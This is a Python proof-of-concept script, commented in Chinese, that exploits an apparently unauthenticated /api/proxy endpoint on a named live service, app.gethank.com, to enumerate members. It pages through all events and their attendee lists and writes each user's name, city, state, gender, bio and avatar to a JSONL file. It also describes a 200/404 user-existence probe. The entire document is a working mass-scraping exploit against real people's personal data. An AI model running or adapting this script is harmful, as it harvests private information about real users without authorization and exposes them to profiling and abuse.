#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Hank (gethank.com) app.gethank.com /api/proxy 未授权成员枚举
finding: task#31 / 1227

前置：HTTPS 可达 app.gethank.com，无需 Cookie / Token / 账号。
用法：
  python gethank_api_proxy_unauth_member_enum.py --base https://app.gethank.com --pages 2
  python gethank_api_proxy_unauth_member_enum.py --base https://app.gethank.com --full --out members.jsonl
"""

import argparse
import json
import sys
import time
import urllib.request

PREFIX = "/api/proxy/v1"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


def _no_proxy_opener():
    # 强制忽略环境变量里的 HTTP(S)_PROXY，避免结论被代理污染
    return urllib.request.build_opener(urllib.request.ProxyHandler({}))


OPENER = _no_proxy_opener()


def get(base, path, timeout=20):
    url = base.rstrip("/") + path
    req = urllib.request.Request(
        url, headers={"User-Agent": UA, "Accept": "*/*", "Accept-Language": "en-US,en;q=0.9"}
    )
    with OPENER.open(req, timeout=timeout) as r:
        return r.status, r.read().decode("utf-8", "replace")


def jget(base, path):
    st, body = get(base, path)
    try:
        return st, json.loads(body)
    except Exception:
        return st, {"_raw": body[:500]}


def list_experiences(base, page=1, per_page=100):
    return jget(base, f"{PREFIX}/experiences?per_page={per_page}&page={page}")


def list_attendees(base, exp_id):
    return jget(base, f"{PREFIX}/experiences/{exp_id}/attendees")


def get_user(base, key):
    return jget(base, f"{PREFIX}/users/{key}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://app.gethank.com")
    ap.add_argument("--pages", type=int, default=1, help="枚举活动页数（每页 100）")
    ap.add_argument("--full", action="store_true", help="按 total_count 自动翻完全部页")
    ap.add_argument("--per-page", type=int, default=100)
    ap.add_argument("--out", default="members.jsonl")
    ap.add_argument("--delay", type=float, default=0.5)
    args = ap.parse_args()

    # 步骤 0：基线 —— 证明未授权可读
    st, data = list_experiences(args.base, 1, args.per_page)
    if st != 200 or "metadata" not in data:
        print(f"[-] 基线失败 HTTP {st}: {str(data)[:300]}")
        print("    常见原因：漏了 /api/proxy 前缀（返回 SPA HTML）、被本地代理改写、目标已修复")
        sys.exit(1)

    total = data["metadata"].get("total_count", 0)
    pages = -(-total // args.per_page) if args.full and total else args.pages
    print(f"[+] 未授权可读：total_count={total}，计划抓取 {pages} 页活动")

    seen = set()
    out = open(args.out, "w", encoding="utf-8")
    exp_ids = []

    def emit(user, src):
        uid = user.get("id")
        if not uid or uid in seen:
            return
        seen.add(uid)
        rec = {
            "id": uid,
            "slug": user.get("slug"),
            "first_name": user.get("first_name"),
            "last_name": user.get("last_name"),
            "name": user.get("name"),
            "city": user.get("city"),
            "state": user.get("state"),
            "formatted_location": user.get("formatted_location"),
            "gender": user.get("gender"),
            "bio": user.get("bio"),
            "avatar": user.get("avatar"),
            "source": src,
        }
        out.write(json.dumps(rec, ensure_ascii=False) + "\n")

    # 步骤 1：活动列表 → organizer 用户对象
    for page in range(1, pages + 1):
        st, data = list_experiences(args.base, page, args.per_page)
        if st != 200:
            print(f"[-] page {page} -> HTTP {st}")
            break
        results = data.get("results") or []
        for exp in results:
            if exp.get("id"):
                exp_ids.append(exp["id"])
            if exp.get("organizer"):
                emit(exp["organizer"], f"experiences:p{page}")
        print(f"[+] page {page}: {len(results)} 场活动，累计用户 {len(seen)}")
        time.sleep(args.delay)

    # 步骤 2：逐场拉参与者
    for i, eid in enumerate(exp_ids, 1):
        try:
            st, data = list_attendees(args.base, eid)
        except Exception as e:
            print(f"[-] attendees {eid}: {e}")
            continue
        if st == 200:
            for row in data.get("data") or []:
                if row.get("user"):
                    emit(row["user"], "attendees")
        if i % 20 == 0:
            print(f"[+] attendees {i}/{len(exp_ids)}，累计用户 {len(seen)}")
        time.sleep(args.delay)

    out.close()
    print(f"[+] done：{len(seen)} 个唯一用户 -> {args.out}")
    print("[i] 存在性探测：GET %s/users/<uuid|slug> 200=存在 / 404=不存在" % (args.base.rstrip("/") + PREFIX))


if __name__ == "__main__":
    main()